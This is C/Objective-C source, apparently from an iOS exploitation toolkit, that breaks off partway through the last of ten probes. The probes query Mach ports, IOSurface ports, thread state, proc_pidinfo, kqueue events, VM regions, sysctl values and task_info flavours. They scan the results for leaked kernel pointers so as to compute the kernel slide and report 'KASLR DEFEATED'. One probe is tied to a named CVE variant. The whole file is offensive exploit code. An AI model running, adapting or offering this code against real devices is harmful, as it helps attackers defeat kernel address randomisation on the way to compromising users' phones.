#import <Foundation/Foundation.h>
#import <IOSurface/IOSurfaceRef.h>
#import <IOKit/IOKitLib.h>
#import <mach/mach.h>
#import <mach/mach_time.h>
#import <mach/mach_port.h>
#import <mach/thread_info.h>
#import <mach/thread_act.h>
#import <mach/task_info.h>
#import <mach/host_info.h>
#import <mach/vm_map.h>
#import <mach/exception_types.h>
#import <mach/mach_error.h>
#import <mach/mach_traps.h>
#import <pthread.h>
#import <signal.h>
#import <dlfcn.h>
#import <sys/sysctl.h>
#import <sys/event.h>
#import <sys/time.h>
#import <unistd.h>

#include "creative_probes.h"
#include "crash_guard.h"
#include "sptm_compat.h"

// mach_vm functions — not in iOS SDK headers, but available at runtime
extern kern_return_t mach_vm_region_recurse(vm_map_t target,
    mach_vm_address_t *address, mach_vm_size_t *size, uint32_t *depth,
    vm_region_recurse_info_t info, mach_msg_type_number_t *infoCnt);

// proc_info structs and proc_pidinfo — shared compat header
#include "proc_info_compat.h"

// IOSurface Mach port private SPI
extern mach_port_t IOSurfaceCreateMachPort(IOSurfaceRef surface);
extern IOSurfaceRef IOSurfaceLookupFromMachPort(mach_port_t port);

#pragma mark — Logging

#define CLOG(r, fmt, ...) do { \
    SPTM_LOG("[CKASLR] " fmt, ##__VA_ARGS__); \
    if ((r)->logbuf_len < CREATIVE_LOG_SIZE - 1) { \
        int _n = snprintf((r)->logbuf + (r)->logbuf_len, \
                          CREATIVE_LOG_SIZE - (size_t)(r)->logbuf_len, \
                          "[CKASLR] " fmt "\n", ##__VA_ARGS__); \
        if (_n > 0) { \
            int _a = (int)(CREATIVE_LOG_SIZE - 1 - (size_t)(r)->logbuf_len); \
            (r)->logbuf_len += (_n < _a) ? _n : _a; \
        } \
    } \
} while (0)

#pragma mark — Helpers

static bool is_kptr(uint64_t val) {
    return (val & 0xFFFFFFF000000000ULL) == 0xFFFFFFF000000000ULL &&
           val > 0xFFFFFFF007000000ULL && val < 0xFFFFFFF800000000ULL;
}

static bool try_slide(creative_kaslr_result_t *r, uint64_t val, const char *src) {
    uint64_t base = 0xFFFFFFF007004000ULL;
    uint64_t slide = val - base;
    if (slide > 0 && slide < 0x100000000ULL && (slide & 0x3FFF) == 0) {
        CLOG(r, "*** KASLR DEFEATED via %s: ptr=0x%llx slide=0x%llx",
             src, (unsigned long long)val, (unsigned long long)slide);
        r->kernel_slide = slide;
        r->kernel_base = base + slide;
        r->kaslr_defeated = true;
        if (r->leak_count < MAX_CREATIVE_LEAKS) {
            creative_leak_t *l = &r->leaks[r->leak_count++];
            l->value = val;
            strlcpy(l->source, src, sizeof(l->source));
            l->confidence = 0;
        }
        return true;
    }
    return false;
}

static bool check_and_record(creative_kaslr_result_t *r, uint64_t val, const char *src) {
    if (!is_kptr(val)) return false;
    CLOG(r, "kernel ptr candidate: 0x%llx from %s", (unsigned long long)val, src);
    if (r->leak_count < MAX_CREATIVE_LEAKS) {
        creative_leak_t *l = &r->leaks[r->leak_count++];
        l->value = val;
        strlcpy(l->source, src, sizeof(l->source));
        l->confidence = 1;
    }
    return try_slide(r, val, src);
}

static void scan_buffer(creative_kaslr_result_t *r, const void *buf, size_t len,
                        const char *tag) {
    const uint64_t *words = (const uint64_t *)buf;
    size_t count = len / sizeof(uint64_t);
    for (size_t i = 0; i < count; i++) {
        if (is_kptr(words[i])) {
            char src[80];
            snprintf(src, sizeof(src), "%s[%zu]", tag, i);
            check_and_record(r, words[i], src);
        }
    }
}

#pragma mark — Probe 1: Shared Region Slide Correlation

bool creative_probe_shared_region(creative_kaslr_result_t *r) {
    CLOG(r, "[1/10] shared region slide correlation...");
    r->probes_run++;

    mach_vm_address_t addr = 0x180000000ULL;
    mach_vm_size_t size = 0;
    uint32_t depth = 0;
    struct vm_region_submap_info_64 info;
    mach_msg_type_number_t count = VM_REGION_SUBMAP_INFO_COUNT_64;

    kern_return_t kr = mach_vm_region_recurse(mach_task_self(), &addr, &size,
                                               &depth, (vm_region_recurse_info_t)&info, &count);
    if (kr != KERN_SUCCESS) {
        CLOG(r, "  mach_vm_region_recurse failed: %s", mach_error_string(kr));
        return false;
    }

    CLOG(r, "  shared region: addr=0x%llx size=0x%llx depth=%u prot=%d/%d",
         (unsigned long long)addr, (unsigned long long)size, depth,
         info.protection, info.max_protection);

    uint64_t slide = addr - 0x180000000ULL;
    CLOG(r, "  shared_cache_slide=0x%llx", (unsigned long long)slide);
    r->shared_cache_slide = slide;
    r->shared_cache_slide_found = (slide != 0);

    uint64_t user_offset = info.user_tag;
    uint64_t obj_id = info.object_id;
    CLOG(r, "  user_tag=%u object_id=0x%llx external_pager=%u share_mode=%u",
         (unsigned)user_offset, (unsigned long long)obj_id,
         info.external_pager, info.share_mode);

    if (is_kptr(obj_id)) {
        return check_and_record(r, obj_id, "shared_region.object_id");
    }

    scan_buffer(r, &info, sizeof(info), "shared_region_info");

    // Try multiple ranges in the shared region
    for (int i = 0; i < 8; i++) {
        addr = 0x180000000ULL + (uint64_t)i * 0x10000000ULL;
        size = 0;
        depth = 0;
        count = VM_REGION_SUBMAP_INFO_COUNT_64;
        kr = mach_vm_region_recurse(mach_task_self(), &addr, &size, &depth,
                                     (vm_region_recurse_info_t)&info, &count);
        if (kr != KERN_SUCCESS) continue;
        if (is_kptr(info.object_id)) {
            char tag[64];
            snprintf(tag, sizeof(tag), "shared_region[%d].object_id", i);
            if (check_and_record(r, info.object_id, tag)) return true;
        }
    }

    r->probes_with_data++;
    return r->kaslr_defeated;
}

#pragma mark — Probe 2: THREAD_IDENTIFIER_INFO

bool creative_probe_thread_id_info(creative_kaslr_result_t *r) {
    CLOG(r, "[2/10] thread_info(THREAD_IDENTIFIER_INFO)...");
    r->probes_run++;

    thread_array_t threads;
    mach_msg_type_number_t thread_count;
    kern_return_t kr = task_threads(mach_task_self(), &threads, &thread_count);
    if (kr != KERN_SUCCESS) {
        CLOG(r, "  task_threads failed: %s", mach_error_string(kr));
        return false;
    }
    CLOG(r, "  %u threads", thread_count);

    for (mach_msg_type_number_t i = 0; i < thread_count && i < 16; i++) {
        // THREAD_IDENTIFIER_INFO
        thread_identifier_info_data_t id_info;
        mach_msg_type_number_t id_count = THREAD_IDENTIFIER_INFO_COUNT;
        kr = thread_info(threads[i], THREAD_IDENTIFIER_INFO,
                        (thread_info_t)&id_info, &id_count);
        if (kr == KERN_SUCCESS) {
            CLOG(r, "  thread[%u] id: handle=0x%llx id=0x%llx dispatch=0x%llx",
                 i, (unsigned long long)id_info.thread_handle,
                 (unsigned long long)id_info.thread_id,
                 (unsigned long long)id_info.dispatch_qaddr);

            if (is_kptr(id_info.thread_handle)) {
                char src[64];
                snprintf(src, sizeof(src), "thread[%u].handle", i);
                if (check_and_record(r, id_info.thread_handle, src)) goto done;
            }
            if (is_kptr(id_info.thread_id)) {
                char src[64];
                snprintf(src, sizeof(src), "thread[%u].id", i);
                if (check_and_record(r, id_info.thread_id, src)) goto done;
            }
        }

        // THREAD_EXTENDED_INFO
        thread_extended_info_data_t ext_info;
        mach_msg_type_number_t ext_count = THREAD_EXTENDED_INFO_COUNT;
        kr = thread_info(threads[i], THREAD_EXTENDED_INFO,
                        (thread_info_t)&ext_info, &ext_count);
        if (kr == KERN_SUCCESS) {
            scan_buffer(r, &ext_info, sizeof(ext_info), "thread_ext_info");
            if (r->kaslr_defeated) goto done;
        }

        // THREAD_BASIC_INFO — scan raw bytes
        thread_basic_info_data_t basic;
        mach_msg_type_number_t basic_count = THREAD_BASIC_INFO_COUNT;
        kr = thread_info(threads[i], THREAD_BASIC_INFO,
                        (thread_info_t)&basic, &basic_count);
        if (kr == KERN_SUCCESS) {
            scan_buffer(r, &basic, sizeof(basic), "thread_basic_info");
            if (r->kaslr_defeated) goto done;
        }
    }

done:
    for (mach_msg_type_number_t i = 0; i < thread_count; i++)
        mach_port_deallocate(mach_task_self(), threads[i]);
    vm_deallocate(mach_task_self(), (vm_address_t)threads,
                  thread_count * sizeof(thread_t));

    r->probes_with_data++;
    return r->kaslr_defeated;
}

#pragma mark — Probe 3: proc_pidinfo Multi-Flavor

bool creative_probe_proc_pidinfo(creative_kaslr_result_t *r) {
    CLOG(r, "[3/10] proc_pidinfo multi-flavor scan...");
    r->probes_run++;

    pid_t pid = getpid();

    // PROC_PIDTBSDINFO
    struct proc_bsdinfo bsd;
    int ret = proc_pidinfo(pid, PROC_PIDTBSDINFO, 0, &bsd, sizeof(bsd));
    if (ret > 0) {
        CLOG(r, "  bsdinfo: pid=%d ppid=%d uid=%d flags=0x%x",
             bsd.pbi_pid, bsd.pbi_ppid, bsd.pbi_uid, bsd.pbi_flags);
        scan_buffer(r, &bsd, sizeof(bsd), "proc_bsdinfo");
    }

    // PROC_PIDTASKINFO
    struct proc_taskinfo task;
    ret = proc_pidinfo(pid, PROC_PIDTASKINFO, 0, &task, sizeof(task));
    if (ret > 0) {
        CLOG(r, "  taskinfo: vsize=%llu res=%llu threads=%d",
             task.pti_virtual_size, task.pti_resident_size,
             task.pti_threadnum);
        scan_buffer(r, &task, sizeof(task), "proc_taskinfo");
    }
    if (r->kaslr_defeated) return true;

    // PROC_PIDTHREADINFO — per-thread
    uint64_t tids[32];
    int tret = proc_pidinfo(pid, PROC_PIDLISTTHREADS, 0, tids, sizeof(tids));
    int nthreads = tret / (int)sizeof(uint64_t);
    CLOG(r, "  threads via proc: %d", nthreads);

    for (int i = 0; i < nthreads && i < 16; i++) {
        struct proc_threadinfo tinfo;
        ret = proc_pidinfo(pid, PROC_PIDTHREADINFO, tids[i], &tinfo, sizeof(tinfo));
        if (ret > 0) {
            CLOG(r, "  thread[%d] tid=%llu pri=%d run=%d flags=0x%x",
                 i, tids[i], tinfo.pth_curpri,
                 tinfo.pth_run_state, tinfo.pth_flags);
            scan_buffer(r, &tinfo, sizeof(tinfo), "proc_threadinfo");
            if (r->kaslr_defeated) return true;
        }
    }

    // PROC_PIDLISTFDS — file descriptor info
    struct proc_fdinfo fds[256];
    ret = proc_pidinfo(pid, PROC_PIDLISTFDS, 0, fds, sizeof(fds));
    int nfds = ret / (int)sizeof(struct proc_fdinfo);
    CLOG(r, "  fds: %d", nfds);
    scan_buffer(r, fds, (size_t)ret, "proc_fdinfo");
    if (r->kaslr_defeated) return true;

    // PROC_PIDREGIONPATHINFO — per-region
    mach_vm_address_t region_addr = 0;
    for (int tries = 0; tries < 32; tries++) {
        struct proc_regionwithpathinfo rinfo;
        ret = proc_pidinfo(pid, PROC_PIDREGIONPATHINFO, region_addr,
                          &rinfo, sizeof(rinfo));
        if (ret <= 0) break;

        uint64_t obj_id = (uint64_t)rinfo.prp_prinfo.pri_obj_id;
        if (is_kptr(obj_id)) {
            char tag[64];
            snprintf(tag, sizeof(tag), "region[0x%llx].obj_id", (unsigned long long)region_addr);
            if (check_and_record(r, obj_id, tag)) return true;
        }

        scan_buffer(r, &rinfo.prp_prinfo, sizeof(rinfo.prp_prinfo), "proc_regioninfo");
        if (r->kaslr_defeated) return true;

        region_addr = rinfo.prp_prinfo.pri_address + rinfo.prp_prinfo.pri_size;
        if (region_addr == 0) break;
    }

    r->probes_with_data++;
    return r->kaslr_defeated;
}

#pragma mark — Probe 4: IOSurface Mach Port Context

bool creative_probe_iosurface_port(creative_kaslr_result_t *r) {
    CLOG(r, "[4/10] IOSurface Mach port context leak...");
    r->probes_run++;

    NSDictionary *props = @{
        (id)kIOSurfaceWidth:           @(64),
        (id)kIOSurfaceHeight:          @(64),
        (id)kIOSurfaceBytesPerRow:     @(256),
        (id)kIOSurfaceBytesPerElement: @(4),
        (id)kIOSurfacePixelFormat:     @((uint32_t)'BGRA'),
    };

    IOSurfaceRef surf = IOSurfaceCreate((__bridge CFDictionaryRef)props);
    if (!surf) {
        CLOG(r, "  IOSurfaceCreate failed");
        return false;
    }

    // IOSurfaceCreateMachPort sends a Mach port that wraps the surface
    mach_port_t port = IOSurfaceCreateMachPort(surf);
    if (port == MACH_PORT_NULL) {
        CLOG(r, "  IOSurfaceCreateMachPort returned NULL");
        CFRelease(surf);
        return false;
    }

    CLOG(r, "  surface id=%u port=0x%x", IOSurfaceGetID(surf), port);

    // mach_port_get_context — historically leaked kernel object address
    mach_port_context_t ctx = 0;
    kern_return_t kr = mach_port_get_context(mach_task_self(), port, &ctx);
    if (kr == KERN_SUCCESS) {
        CLOG(r, "  port context=0x%llx", (unsigned long long)ctx);
        if (is_kptr(ctx)) {
            check_and_record(r, ctx, "iosurface_port.context");
        }
    } else {
        CLOG(r, "  mach_port_get_context failed: %s", mach_error_string(kr));
    }

    // Also try kobject on this port
    natural_t kotype = 0;
    mach_vm_address_t kaddr = 0;
    kr = mach_port_kobject(mach_task_self(), port, &kotype, (mach_vm_address_t *)&kaddr);
    if (kr == KERN_SUCCESS) {
        CLOG(r, "  port kobject: type=%u addr=0x%llx",
             kotype, (unsigned long long)kaddr);
        if (is_kptr(kaddr)) {
            check_and_record(r, kaddr, "iosurface_port.kobject");
        }
    }

    // mach_port_request_notification — might cause the kernel to return info
    mach_port_t prev = MACH_PORT_NULL;
    mach_port_t notify_port;
    mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &notify_port);
    mach_port_insert_right(mach_task_self(), notify_port, notify_port,
                           MACH_MSG_TYPE_MAKE_SEND);

    kr = mach_port_request_notification(mach_task_self(), port,
                                         MACH_NOTIFY_NO_SENDERS, 0,
                                         notify_port, MACH_MSG_TYPE_MAKE_SEND_ONCE,
                                         &prev);
    if (kr == KERN_SUCCESS && prev != MACH_PORT_NULL) {
        mach_port_context_t prev_ctx = 0;
        mach_port_get_context(mach_task_self(), prev, &prev_ctx);
        CLOG(r, "  prev notify port=0x%x ctx=0x%llx",
             prev, (unsigned long long)prev_ctx);
        if (is_kptr(prev_ctx))
            check_and_record(r, prev_ctx, "iosurface_port.prev_notify_ctx");
    }

    // Try IOSurfaceLookupFromMachPort and create multiple ports to scan
    for (int i = 0; i < 4; i++) {
        mach_port_t p2 = IOSurfaceCreateMachPort(surf);
        if (p2 != MACH_PORT_NULL) {
            mach_port_context_t c2 = 0;
            mach_port_get_context(mach_task_self(), p2, &c2);
            if (c2 != ctx && is_kptr(c2)) {
                char tag[64];
                snprintf(tag, sizeof(tag), "iosurface_port[%d].context", i);
                check_and_record(r, c2, tag);
            }
            mach_port_deallocate(mach_task_self(), p2);
        }
    }

    mach_port_deallocate(mach_task_self(), port);
    mach_port_deallocate(mach_task_self(), notify_port);
    CFRelease(surf);

    r->probes_with_data++;
    return r->kaslr_defeated;
}

#pragma mark — Probe 5: Thread State Scan (exc message path disabled — crashes on 27.x)

bool creative_probe_mach_exception(creative_kaslr_result_t *r) {
    CLOG(r, "[5/10] Thread state scan for leaked kptrs...");
    r->probes_run++;

    mach_port_t exc_port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &exc_port);
    if (kr != KERN_SUCCESS) {
        CLOG(r, "  allocate exc port failed");
        return false;
    }
    mach_port_insert_right(mach_task_self(), exc_port, exc_port, MACH_MSG_TYPE_MAKE_SEND);

    // Skip deliberate-fault path — just scan existing thread states for kptrs
    (void)exc_port;
    thread_array_t threads;
    mach_msg_type_number_t thread_count;
    kr = task_threads(mach_task_self(), &threads, &thread_count);
    if (kr == KERN_SUCCESS) {
        for (mach_msg_type_number_t i = 0; i < thread_count && i < 8; i++) {
            arm_thread_state64_t ts;
            mach_msg_type_number_t ts_count = ARM_THREAD_STATE64_COUNT;
            kr = thread_get_state(threads[i], ARM_THREAD_STATE64,
                                 (thread_state_t)&ts, &ts_count);
            if (kr == KERN_SUCCESS) {
                scan_buffer(r, &ts, sizeof(ts), "arm_thread_state64");
                if (r->kaslr_defeated) break;
            }

            // ARM_EXCEPTION_STATE64
            arm_exception_state64_t es;
            mach_msg_type_number_t es_count = ARM_EXCEPTION_STATE64_COUNT;
            kr = thread_get_state(threads[i], ARM_EXCEPTION_STATE64,
                                 (thread_state_t)&es, &es_count);
            if (kr == KERN_SUCCESS) {
                CLOG(r, "  thread[%u] exc_state: far=0x%llx esr=0x%x",
                     i, (unsigned long long)es.__far, es.__esr);
                if (is_kptr(es.__far)) {
                    char tag[64];
                    snprintf(tag, sizeof(tag), "thread[%u].exc_far", i);
                    check_and_record(r, es.__far, tag);
                }
                scan_buffer(r, &es, sizeof(es), "arm_exc_state64");
                if (r->kaslr_defeated) break;
            }
        }
        for (mach_msg_type_number_t i = 0; i < thread_count; i++)
            mach_port_deallocate(mach_task_self(), threads[i]);
        vm_deallocate(mach_task_self(), (vm_address_t)threads,
                      thread_count * sizeof(thread_t));
    }

    mach_port_deallocate(mach_task_self(), exc_port);

    r->probes_with_data++;
    return r->kaslr_defeated;
}

#pragma mark — Probe 6: kqueue/kevent Extended Data

bool creative_probe_kqueue(creative_kaslr_result_t *r) {
    CLOG(r, "[6/10] kqueue/kevent extended data scan...");
    r->probes_run++;

    int kq = kqueue();
    if (kq < 0) {
        CLOG(r, "  kqueue() failed");
        return false;
    }

    // EVFILT_MACHPORT on host port
    {
        mach_port_t host = mach_host_self();
        struct kevent64_s ev;
        EV_SET64(&ev, host, EVFILT_MACHPORT, EV_ADD | EV_ENABLE | EV_ONESHOT,
                 0, 0, 0, 0, 0);
        int ret = kevent64(kq, &ev, 1, NULL, 0, 0, NULL);
        CLOG(r, "  EVFILT_MACHPORT(host): kevent64=%d", ret);

        struct kevent64_s out[4];
        struct timespec ts = {0, 1000000}; // 1ms
        ret = kevent64(kq, NULL, 0, out, 4, 0, &ts);
        for (int i = 0; i < ret; i++) {
            CLOG(r, "  ev[%d]: ident=0x%llx data=0x%llx udata=0x%llx ext0=0x%llx ext1=0x%llx",
                 i, out[i].ident, (unsigned long long)out[i].data,
                 (unsigned long long)out[i].udata,
                 (unsigned long long)out[i].ext[0],
                 (unsigned long long)out[i].ext[1]);
            if (is_kptr((uint64_t)out[i].data))
                check_and_record(r, (uint64_t)out[i].data, "kevent_machport.data");
            if (is_kptr((uint64_t)out[i].udata))
                check_and_record(r, (uint64_t)out[i].udata, "kevent_machport.udata");
            if (is_kptr(out[i].ext[0]))
                check_and_record(r, out[i].ext[0], "kevent_machport.ext0");
            if (is_kptr(out[i].ext[1]))
                check_and_record(r, out[i].ext[1], "kevent_machport.ext1");
        }
    }
    if (r->kaslr_defeated) { close(kq); return true; }

    // EVFILT_TIMER
    {
        struct kevent64_s ev;
        EV_SET64(&ev, 0x42, EVFILT_TIMER, EV_ADD | EV_ONESHOT, NOTE_NSECONDS,
                 1000, 0, 0, 0);
        kevent64(kq, &ev, 1, NULL, 0, 0, NULL);
        usleep(2000);

        struct kevent64_s out[4];
        struct timespec ts = {0, 5000000};
        int ret = kevent64(kq, NULL, 0, out, 4, 0, &ts);
        for (int i = 0; i < ret; i++) {
            CLOG(r, "  timer ev[%d]: data=0x%llx ext0=0x%llx ext1=0x%llx",
                 i, (unsigned long long)out[i].data,
                 (unsigned long long)out[i].ext[0],
                 (unsigned long long)out[i].ext[1]);
            scan_buffer(r, &out[i], sizeof(out[i]), "kevent_timer");
        }
    }
    if (r->kaslr_defeated) { close(kq); return true; }

    // EVFILT_PROC — SKIPPED: triggers Mach exception on iOS 27.x sandbox
    CLOG(r, "  EVFILT_PROC: skipped (sandbox restriction on 27.x)");

    // EVFILT_READ on a pipe
    {
        int pfd[2];
        if (pipe(pfd) == 0) {
            write(pfd[1], "AAAA", 4);
            struct kevent64_s ev;
            EV_SET64(&ev, pfd[0], EVFILT_READ, EV_ADD | EV_ENABLE | EV_ONESHOT,
                     0, 0, 0, 0, 0);
            kevent64(kq, &ev, 1, NULL, 0, 0, NULL);

            struct kevent64_s out[4];
            struct timespec ts = {0, 5000000};
            int ret = kevent64(kq, NULL, 0, out, 4, 0, &ts);
            for (int i = 0; i < ret; i++) {
                CLOG(r, "  pipe ev[%d]: data=0x%llx ext0=0x%llx ext1=0x%llx",
                     i, (unsigned long long)out[i].data,
                     (unsigned long long)out[i].ext[0],
                     (unsigned long long)out[i].ext[1]);
                scan_buffer(r, &out[i], sizeof(out[i]), "kevent_pipe");
            }
            close(pfd[0]);
            close(pfd[1]);
        }
    }

    close(kq);
    r->probes_with_data++;
    return r->kaslr_defeated;
}

#pragma mark — Probe 7: vm_region_recurse_64 Full Address Space

bool creative_probe_vm_region(creative_kaslr_result_t *r) {
    CLOG(r, "[7/10] vm_region_recurse_64 full scan...");
    r->probes_run++;

    mach_vm_address_t addr = 0;
    int regions = 0;
    int kptr_regions = 0;

    while (addr < 0x800000000000ULL && regions < 512) {
        mach_vm_size_t size = 0;
        uint32_t depth = 0;
        struct vm_region_submap_info_64 info;
        mach_msg_type_number_t count = VM_REGION_SUBMAP_INFO_COUNT_64;

        kern_return_t kr = mach_vm_region_recurse(mach_task_self(), &addr, &size,
                                                   &depth, (vm_region_recurse_info_t)&info, &count);
        if (kr != KERN_SUCCESS) break;
        regions++;

        // Check object_id — this is sometimes a vm_object kernel pointer
        if (is_kptr(info.object_id)) {
            char tag[80];
            snprintf(tag, sizeof(tag), "vm_region[0x%llx].object_id", (unsigned long long)addr);
            CLOG(r, "  *** %s = 0x%llx", tag, (unsigned long long)info.object_id);
            check_and_record(r, info.object_id, tag);
            kptr_regions++;
            if (r->kaslr_defeated) return true;
        }

        // Scan entire info struct for stray pointers
        const uint64_t *words = (const uint64_t *)&info;
        for (size_t i = 0; i < sizeof(info) / 8; i++) {
            if (is_kptr(words[i]) && words[i] != info.object_id) {
                char tag[80];
                snprintf(tag, sizeof(tag), "vm_region[0x%llx].field[%zu]",
                         (unsigned long long)addr, i);
                check_and_record(r, words[i], tag);
                if (r->kaslr_defeated) return true;
            }
        }

        addr += size;
        if (size == 0) break;
    }

    CLOG(r, "  scanned %d regions, %d with kernel pointers", regions, kptr_regions);
    r->probes_with_data++;
    return r->kaslr_defeated;
}

#pragma mark — Probe 8: Port Context on Well-Known Ports

bool creative_probe_port_context(creative_kaslr_result_t *r) {
    CLOG(r, "[8/10] mach_port_get_context on well-known ports...");
    r->probes_run++;

    struct { mach_port_t port; const char *name; } targets[] = {
        { mach_host_self(), "host" },
        { mach_task_self(), "task" },
        { MACH_PORT_NULL, NULL }
    };

    // Also get bootstrap port
    mach_port_t bootstrap;
    task_get_special_port(mach_task_self(), TASK_BOOTSTRAP_PORT, &bootstrap);
    if (bootstrap != MACH_PORT_NULL) {
        targets[2] = (typeof(targets[0])){ bootstrap, "bootstrap" };
    }

    for (int i = 0; i < 3; i++) {
        if (targets[i].port == MACH_PORT_NULL) continue;

        mach_port_context_t ctx = 0;
        kern_return_t kr = mach_port_get_context(mach_task_self(), targets[i].port, &ctx);
        if (kr == KERN_SUCCESS) {
            CLOG(r, "  %s(0x%x): context=0x%llx",
                 targets[i].name, targets[i].port, (unsigned long long)ctx);
            if (is_kptr(ctx)) {
                char tag[64];
                snprintf(tag, sizeof(tag), "port_ctx.%s", targets[i].name);
                check_and_record(r, ctx, tag);
            }
        }
    }

    // Scan task special ports
    const int special_ports[] = {
        TASK_BOOTSTRAP_PORT,
        TASK_ACCESS_PORT,
        TASK_HOST_PORT,
    };
    for (int i = 0; i < 3; i++) {
        mach_port_t sp;
        kern_return_t kr = task_get_special_port(mach_task_self(), special_ports[i], &sp);
        if (kr == KERN_SUCCESS && sp != MACH_PORT_NULL) {
            mach_port_context_t ctx = 0;
            kr = mach_port_get_context(mach_task_self(), sp, &ctx);
            if (kr == KERN_SUCCESS && ctx != 0) {
                CLOG(r, "  special_port[%d](0x%x): context=0x%llx",
                     i, sp, (unsigned long long)ctx);
                if (is_kptr(ctx)) {
                    char tag[64];
                    snprintf(tag, sizeof(tag), "special_port[%d].ctx", i);
                    check_and_record(r, ctx, tag);
                }
            }
        }
    }

    // host_info flavors — scan for leaked pointers
    {
        host_basic_info_data_t hbi;
        mach_msg_type_number_t hbi_count = HOST_BASIC_INFO_COUNT;
        kern_return_t kr = host_info(mach_host_self(), HOST_BASIC_INFO,
                                     (host_info_t)&hbi, &hbi_count);
        if (kr == KERN_SUCCESS) {
            scan_buffer(r, &hbi, sizeof(hbi), "host_basic_info");
        }

        vm_statistics64_data_t vm64;
        mach_msg_type_number_t vm64_count = HOST_VM_INFO64_COUNT;
        kr = host_statistics64(mach_host_self(), HOST_VM_INFO64,
                               (host_info64_t)&vm64, &vm64_count);
        if (kr == KERN_SUCCESS) {
            scan_buffer(r, &vm64, sizeof(vm64), "host_vm_info64");
        }
    }

    r->probes_with_data++;
    return r->kaslr_defeated;
}

#pragma mark — Probe 9: sysctl Kernel Info Leaks

bool creative_probe_sysctl(creative_kaslr_result_t *r) {
    CLOG(r, "[9/10] sysctl kernel info scan...");
    r->probes_run++;

    // kern.bootargs — may contain kernel addresses in debug builds
    char bootargs[512] = {0};
    size_t bootargs_len = sizeof(bootargs);
    if (sysctlbyname("kern.bootargs", bootargs, &bootargs_len, NULL, 0) == 0) {
        CLOG(r, "  bootargs: \"%s\"", bootargs);
    }

    // kern.version
    char version[256] = {0};
    size_t version_len = sizeof(version);
    if (sysctlbyname("kern.version", version, &version_len, NULL, 0) == 0) {
        CLOG(r, "  version: \"%s\"", version);
    }

    // Various numeric sysctls that might leak addresses
    struct { const char *name; } probes[] = {
        { "kern.slide" },
        { "vm.kernel_page_size" },
        { "kern.maxfilesperproc" },
        { "kern.task_exc_guard_default" },
        { "kern.monotonic.task_thread_counting" },
        { "kern.secure_kernel" },
        { "security.mac.sandbox.sentinel" },
        { "kern.ipc_portbt" },
        { "hw.memsize" },
        { "hw.pagesize_compat" },
    };

    for (size_t i = 0; i < sizeof(probes) / sizeof(probes[0]); i++) {
        uint64_t val = 0;
        size_t val_len = sizeof(val);
        int ret = sysctlbyname(probes[i].name, &val, &val_len, NULL, 0);
        if (ret == 0) {
            CLOG(r, "  %s = 0x%llx (%llu)",
                 probes[i].name, (unsigned long long)val, (unsigned long long)val);
            if (is_kptr(val)) {
                char tag[80];
                snprintf(tag, sizeof(tag), "sysctl.%s", probes[i].name);
                check_and_record(r, val, tag);
            }
        }
    }

    // kern.proc.all — scan process list for leaked kernel addresses
    int mib[4] = { CTL_KERN, KERN_PROC, KERN_PROC_ALL, 0 };
    size_t buf_len = 0;
    if (sysctl(mib, 3, NULL, &buf_len, NULL, 0) == 0 && buf_len > 0) {
        void *buf = malloc(buf_len);
        if (buf && sysctl(mib, 3, buf, &buf_len, NULL, 0) == 0) {
            int nprocs = (int)(buf_len / sizeof(struct kinfo_proc));
            CLOG(r, "  kern.proc.all: %d procs (%zu bytes)", nprocs, buf_len);

            struct kinfo_proc *procs = (struct kinfo_proc *)buf;
            for (int i = 0; i < nprocs && i < 64; i++) {
                // e_paddr was historically a kernel pointer
                uint64_t paddr = (uint64_t)(uintptr_t)procs[i].kp_eproc.e_paddr;
                if (is_kptr(paddr)) {
                    char tag[80];
                    snprintf(tag, sizeof(tag), "proc[%d].e_paddr", i);
                    check_and_record(r, paddr, tag);
                }
            }

            // Also scan the raw buffer for any stray kernel pointers
            const uint64_t *words = (const uint64_t *)buf;
            size_t nwords = buf_len / 8;
            int kptrs_found = 0;
            for (size_t i = 0; i < nwords && kptrs_found < 8; i++) {
                if (is_kptr(words[i])) {
                    char tag[64];
                    snprintf(tag, sizeof(tag), "proclist.word[%zu]", i);
                    check_and_record(r, words[i], tag);
                    kptrs_found++;
                }
            }
            if (kptrs_found > 0)
                CLOG(r, "  found %d kernel pointer candidates in proc list", kptrs_found);
        }
        free(buf);
    }

    r->probes_with_data++;
    return r->kaslr_defeated;
}

#pragma mark — Probe 10: Kernel State in Logs (CVE-2026-28987 variant)

bool creative_probe_log_state(creative_kaslr_result_t *r) {
    CLOG(r, "[10/10] kernel state via task_info extended flavors...");
    r->probes_run++;

    // TASK_EXTMOD_INFO — external modification hints
    {
        task_extmod_info_data_t extmod;
        mach_msg_type_number_t count = TASK_EXTMOD_INFO_COUNT;
        kern_return_t kr = task_info(mach_task_self(), TASK_EXTMOD_INFO,
                                     (task_info_t)&extmod, &count);
        if (kr == KERN_SUCCESS) {
            CLOG(r, "  TASK_EXTMOD_INFO: count=%u", count);
            scan_buffer(r, &extmod, count * sizeof(natural_t), "task_extmod");
            if (r->kaslr_defeated) return true;
        } else {
            CLOG(r, "  TASK_EXTMOD_INFO: %s", mach_error_string(kr));
        }
    }

    // TASK_VM_INFO — detailed VM info that may contain kernel pointers
    {
        task_vm_info_data_t vminfo;
        mach_msg_type_number_t count = TASK_VM_INFO_COUNT;
        kern_return_t kr = task_info(mach_task_self(), TASK_VM_INFO,
                                     (task_info_t)&vminfo, &count);
        if (kr == KERN_SUCCESS) {
            CLOG(r, "  TASK_VM_INFO: vsize=%llu res=%llu "
                     "page_size=%d min_addr=0x%llx max_addr=0x%llx",
                 (unsigned long long)vminfo.virtual_size,
                 (unsigned long long)vminfo.resident_size,
                 vminfo.page_size,
                 (unsigned long long)vminfo.min_address,
                 (unsigned long long)vminfo.max_address);
            scan_buffer(r, &vminfo, count * sizeof(natural_t), "task_vm_info");
            if (r->kaslr_defeated) return true;
        }
    }

    // TASK_FLAGS_INFO
    {
        task_flags_info_data_t flags;
        mach_msg_type_number_t count = TASK_FLAGS_INFO_COUNT;
        kern_return_t kr = task_info(mach_task_self(), TASK_FLAGS_INFO,
                                     (task_info_t)&flags, &count);
        if (kr == KERN_SUCCESS) {
            CLOG(r, "  TASK_FLAGS_INFO: flags=0x%x", flags.flags);
            scan_buffer(r, &flags, count * sizeof(natural_t), "task_flags");
        }
    }

    // MACH_TASK_BASIC_INFO
    {
        mach_task_basic_info_data_t basic;
        mach_msg_type_number_t count = MACH_TASK_BASIC_INFO_COUNT;
        kern_return_t kr = task_info(mach_task_self(), MACH_TASK_BASIC_INFO,
                                     (task_info_t)&basic, &count);
        if (kr == KERN_SUCCESS) {
